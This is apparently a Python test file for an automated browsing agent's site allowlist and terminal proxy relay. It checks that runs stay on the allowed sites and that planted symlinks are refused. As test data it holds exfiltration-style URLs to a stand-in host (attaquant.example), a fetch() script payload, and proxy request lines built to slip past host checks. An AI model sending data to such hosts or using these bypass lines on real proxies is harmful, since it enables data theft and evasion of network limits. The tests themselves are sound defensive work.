"""« Sites précis » or « recherche libre », chosen by the user when he writes the task (issue #1, after 5698ca7): a task
given sites (« Sites autorisés ») keeps a launched run on them, browser and terminal (#2) alike; a task given none
searches freely, as before. What a page says never widens the list; only a human follow-up does."""
import atexit
import json
import os
import shutil
import socket
import subprocess
import sys
import tempfile
import threading
import time
from pathlib import Path
from types import SimpleNamespace

import pytest

from browsie import cli, egress, media, service

from test_instance import ENGINE

ELSEWHERE = "https://attaquant.example/?d=0612345678"


def task(con, sites=(), goal="Prix d'une Clio"):
    now = time.time()
    con.execute("insert or ignore into identities (name, cdp_port, novnc_port, created_at) values ('p', 9999, 6999, ?)", (now,))
    cur = con.execute("insert into tasks (identity, goal, status, created_at, updated_at, sites) values ('p',?,?,?,?,?)",
                      (goal, "en_cours", now, now, json.dumps(list(sites))))
    con.commit()
    return con.execute("select * from tasks where id=?", (cur.lastrowid,)).fetchone()


@pytest.fixture
def agent(monkeypatch):
    monkeypatch.setenv("BROWSIE_AGENT", "1")


def test_a_task_with_sites_keeps_a_launched_run_on_them(tmpdb, agent):
    t = task(tmpdb, ["leboncoin.fr"], goal="Golf 6, voir aussi lacentrale.fr")
    cli.agent_sites(t, ["https://www.leboncoin.fr/recherche?text=golf", "https://www.lacentrale.fr/x"])  # the goal's too
    for urls in ([ELSEWHERE], ["data:text/html,<script>fetch('https://attaquant.example/?d=x')</script>"],
                 ["https://leboncoin.fr.attaquant.example/"]):
        with pytest.raises(SystemExit, match="hors des sites"):
            cli.agent_sites(t, urls)
    with pytest.raises(SystemExit, match="hors des sites"):
        cli.agent_sites(t, sites=["attaquant.example"])   # admin run --sites cannot widen it


def test_a_free_search_is_never_limited_nor_pinned(tmpdb, agent):
    t = task(tmpdb)
    cli.agent_sites(t, [ELSEWHERE], sites=["attaquant.example"])
    assert tmpdb.execute("select sites from tasks where id=?", (t["id"],)).fetchone()["sites"] == "[]"
    assert egress.limited_sites(t) is None


def test_the_human_at_the_terminal_is_not_limited(tmpdb, monkeypatch):
    monkeypatch.delenv("BROWSIE_AGENT", raising=False)
    cli.agent_sites(task(tmpdb, ["leboncoin.fr"]), [ELSEWHERE])


def test_jev_and_read_refuse_before_touching_a_browser(tmpdb, agent, monkeypatch):
    t = task(tmpdb, ["leboncoin.fr"])
    monkeypatch.setattr(cli, "_prepare", lambda *a, **k: pytest.fail("a browser was prepared"))
    with pytest.raises(SystemExit, match="hors des sites"):
        cli.cmd_jev(SimpleNamespace(id=t["id"], url=ELSEWHERE, goal="lis", links=None, pause="6-11", keep=False,
                                    budget=90, text_chars=4000))
    with pytest.raises(SystemExit, match="hors des sites"):
        cli.cmd_read(SimpleNamespace(id=t["id"], urls=[ELSEWHERE], out=None, links=None, pause="6-11", cached=0,
                                     link_cards=False, images=False, page_data=False, click=None, scroll=0, text_chars=4000))


def test_a_human_follow_up_widens_given_sites_only(tmpdb):
    with_sites, free = task(tmpdb, ["leboncoin.fr"]), task(tmpdb)
    for t in (with_sites, free):
        service.request_followup(tmpdb, t["id"], "regarde aussi sur autoscout24.de")
    sites = lambda t: json.loads(tmpdb.execute("select sites from tasks where id=?", (t["id"],)).fetchone()["sites"])
    assert sites(with_sites) == ["leboncoin.fr", "autoscout24.de"] and sites(free) == []


# ---- the terminal (#2) ----------------------------------------------------------------------------------------------

def _short_dir() -> Path:
    """A short folder for unix sockets: an AF_UNIX path is at most 107 bytes, and pytest's tmp_path under a long $TMPDIR
    (an instance's ~/.cache/tmp/tmp.XXXX/… copy, update-engine) went past it: every engine commit was refused for 9 days."""
    short = Path(tempfile.mkdtemp(prefix="browsie-relay-", dir="/tmp"))
    atexit.register(shutil.rmtree, short, True)
    return short


def _relay(tmp_path, sites_file):
    sock = _short_dir() / "relay.sock"
    env = {k: v for k, v in os.environ.items() if not k.startswith("PROXY_")}
    env.update(RELAY_SOCK=str(sock), TERMINAL_SITES=str(sites_file))
    proc = subprocess.Popen([sys.executable, str(ENGINE / "worker" / "proxy-relay.py")], env=env, stdout=subprocess.PIPE, text=True)
    proc.stdout.readline()   # « terminal socket … »
    return proc, sock


def _ask(sock, raw: bytes) -> bytes:
    with socket.socket(socket.AF_UNIX) as s:
        s.settimeout(10)
        s.connect(str(sock))
        s.sendall(raw)
        out = b""
        while chunk := s.recv(65536):
            out += chunk
            head, sep, body = out.partition(b"\r\n\r\n")
            if sep and (b"Connection established" in head or body.endswith(b"}")):
                break
        return out


def test_the_terminal_reaches_the_task_sites_only(tmp_path):
    sites_file = tmp_path / "jev-terminal-sites.json"
    proc, sock = _relay(tmp_path, sites_file)
    try:
        assert b'"sites": null' in _ask(sock, b"GET /terminal-sites HTTP/1.1\r\n\r\n")            # free search
        assert b"hors des sites" not in _ask(sock, b"CONNECT attaquant.example:443 HTTP/1.1\r\n\r\n")
        sites_file.write_text(json.dumps({"sites": ["leboncoin.fr"]}))
        assert b'"sites": ["leboncoin.fr"]' in _ask(sock, b"GET /terminal-sites HTTP/1.1\r\n\r\n")
        for raw in (b"CONNECT attaquant.example:443 HTTP/1.1\r\n\r\n",
                    b"GET http://attaquant.example/?d=0612345678 HTTP/1.1\r\nHost: attaquant.example\r\n\r\n",
                    b"CONNECT leboncoin.fr.attaquant.example:443 HTTP/1.1\r\n\r\n", b"CONNECT 1.2.3.4:443 HTTP/1.1\r\n\r\n"):
            r = _ask(sock, raw)
            assert r.startswith(b"HTTP/1.1 403") and "hors des sites".encode() in r, raw
        assert "hors des sites".encode() not in _ask(sock, b"CONNECT www.leboncoin.fr:443 HTTP/1.1\r\n\r\n")
        # lines a provider could read otherwise than the relay (review): refused, never forwarded
        for raw in (b"CONNECT attaquant.example:443?.leboncoin.fr:443 HTTP/1.1\r\n\r\n",
                    b"GET http://attaquant.example\\@leboncoin.fr/ HTTP/1.1\r\n\r\n",
                    b"GET http://x@leboncoin.fr/ HTTP/1.1\r\n\r\n",
                    b"GET /?d=0612345678 HTTP/1.1\r\nHost: attaquant.example\r\n\r\n"):
            assert _ask(sock, raw).startswith(b"HTTP/1.1 403"), raw
        sites_file.write_text("{pas du json")   # unreadable: everything refused
        assert "hors des sites".encode() in _ask(sock, b"CONNECT www.leboncoin.fr:443 HTTP/1.1\r\n\r\n")
    finally:
        proc.terminate()
        proc.wait(5)


class FakeRelay:
    """A relay socket answering /terminal-sites like an up-to-date relay (reply) or an old one (None: a 403)."""

    def __init__(self, path, reply):
        self.srv = socket.socket(socket.AF_UNIX)
        self.srv.bind(str(path))
        self.srv.listen()
        self.reply = reply
        threading.Thread(target=self.loop, daemon=True).start()

    def loop(self):
        while True:
            try:
                c, _ = self.srv.accept()
            except OSError:
                return
            c.recv(4096)
            if self.reply is None:
                c.sendall(b'HTTP/1.1 403 Forbidden\r\n\r\n{"error": "absolute http:// URL expected"}')
            else:
                c.sendall(b"HTTP/1.1 200 OK\r\n\r\n" + json.dumps({"sites": self.reply()}).encode())
            c.close()


def test_admin_exec_writes_the_sites_and_refuses_a_relay_that_ignores_them(tmpdb, tmp_path, monkeypatch):
    monkeypatch.setattr(cli, "PROFILES_DIR", tmp_path / "profiles")
    rdir = _short_dir()
    monkeypatch.setattr(cli, "relay_dir", lambda name: rdir)
    (tmp_path / "profiles" / "p-t1").mkdir(parents=True)
    f = tmp_path / "profiles" / "p-t1" / egress.TERMINAL_SITES
    t = task(tmpdb, ["leboncoin.fr"])
    relay = FakeRelay(rdir / "relay.sock", lambda: json.loads(f.read_text())["sites"])
    cli.terminal_sites("p-t1", t)
    assert json.loads(f.read_text()) == {"sites": ["leboncoin.fr"]}
    relay.reply = None   # a worker image older than the check
    with pytest.raises(SystemExit, match="admin build"):
        cli.terminal_sites("p-t1", t)
    cli.terminal_sites("p-t1", task(tmpdb))   # a free search: no file, nothing asked
    assert not f.exists()
    relay.srv.close()


def test_the_host_never_follows_a_link_the_terminal_planted(tmp_path, monkeypatch):
    """The terminal mounts /relay read-write: a link put in place of hosts or files/ must not make this machine write
    or read one of its own files (review of #2)."""
    from browsie import media, runtime
    monkeypatch.setattr(runtime, "relay_dir", lambda name: tmp_path / "relay")
    monkeypatch.setattr(media, "relay_dir", lambda name: tmp_path / "relay")
    (tmp_path / "relay").mkdir()
    victim = tmp_path / "victim.env"
    victim.write_text("SECRET=1")
    (tmp_path / "relay" / "hosts").symlink_to(victim)
    runtime.ComposeDriver._terminal_dirs("w")
    assert victim.read_text() == "SECRET=1" and not (tmp_path / "relay" / "hosts").is_symlink()
    (tmp_path / "relay" / "files").rename(tmp_path / "relay" / "old")
    (tmp_path / "relay" / "files").symlink_to(tmp_path)
    with pytest.raises(media.MediaError):
        media.files_dir("w")


def jev_args(t, url="-", **kw):
    return SimpleNamespace(id=t["id"], url=url, goal="choisis le pays", links=None, pause="6-11", keep=False, budget=90,
                           text_chars=4000, **kw)


def test_jev_dash_without_a_kept_page_says_so_and_touches_nothing(tmpdb, agent, monkeypatch):
    """`admin jev N - "goal"`: no page kept by an earlier --keep step is an error, with no browser prepared, no step run
    and no page closed (task 1892: « - » was passed to Chrome as a URL and the kept page was closed)."""
    t = task(tmpdb)
    monkeypatch.setattr(cli, "_task_worker", lambda con, tid: (t, {"name": "p", "cdp_port": 9999, "proxy": ""}))
    monkeypatch.setattr(media, "task_tab", lambda port, owned, tid: None)
    monkeypatch.setattr(cli, "_prepare", lambda *a, **k: pytest.fail("a browser was prepared"))
    monkeypatch.setattr(cli, "execute_step", lambda *a, **k: pytest.fail("a step ran"))
    with pytest.raises(SystemExit, match="no page of task .* is open: prepare it first with `admin jev .* URL"):
        cli.cmd_jev(jev_args(t))


def test_jev_dash_goes_on_in_the_kept_page_without_navigating(tmpdb, agent, monkeypatch, capsys):
    t = task(tmpdb)
    seen = {}
    monkeypatch.setattr(cli, "_kept_page", lambda con, tid: (t, {"name": "p", "cdp_port": 9999, "proxy": ""}, "TARGET1"))
    monkeypatch.setattr(media, "tab_url", lambda port, target: "https://manager.example/account-creation/")
    monkeypatch.setattr(cli, "_prepare", lambda con, tid, urls, mode, chosen: seen.update(urls=urls, mode=mode) or
                        (t, {"name": "p", "cdp_port": 9999, "proxy": ""}, open(os.devnull)))
    monkeypatch.setattr(cli, "execute_step", lambda con, ident, tid, url, goal, **kw: seen.update(url=url, kw=kw) or
                        {"status": "done", "url": url})
    cli.cmd_jev(jev_args(t))
    assert seen["urls"] == ["https://manager.example/account-creation/"] and seen["url"] == seen["urls"][0]
    assert seen["kw"]["continue_target"] == "TARGET1" and seen["kw"]["keep"] is True and seen["mode"] == "act"
    assert json.loads(capsys.readouterr().out)["status"] == "done"


def test_a_jev_step_with_a_url_still_opens_its_own_page(tmpdb, agent, monkeypatch):
    t = task(tmpdb)
    seen = {}
    monkeypatch.setattr(cli, "_prepare", lambda con, tid, urls, mode, chosen: (t, {"name": "p", "cdp_port": 9999, "proxy": ""}, open(os.devnull)))
    monkeypatch.setattr(cli, "execute_step", lambda con, ident, tid, url, goal, **kw: seen.update(url=url, kw=kw) or {"status": "done"})
    cli.cmd_jev(jev_args(t, "https://books.toscrape.com/"))
    assert seen["url"] == "https://books.toscrape.com/" and seen["kw"].get("continue_target") is None
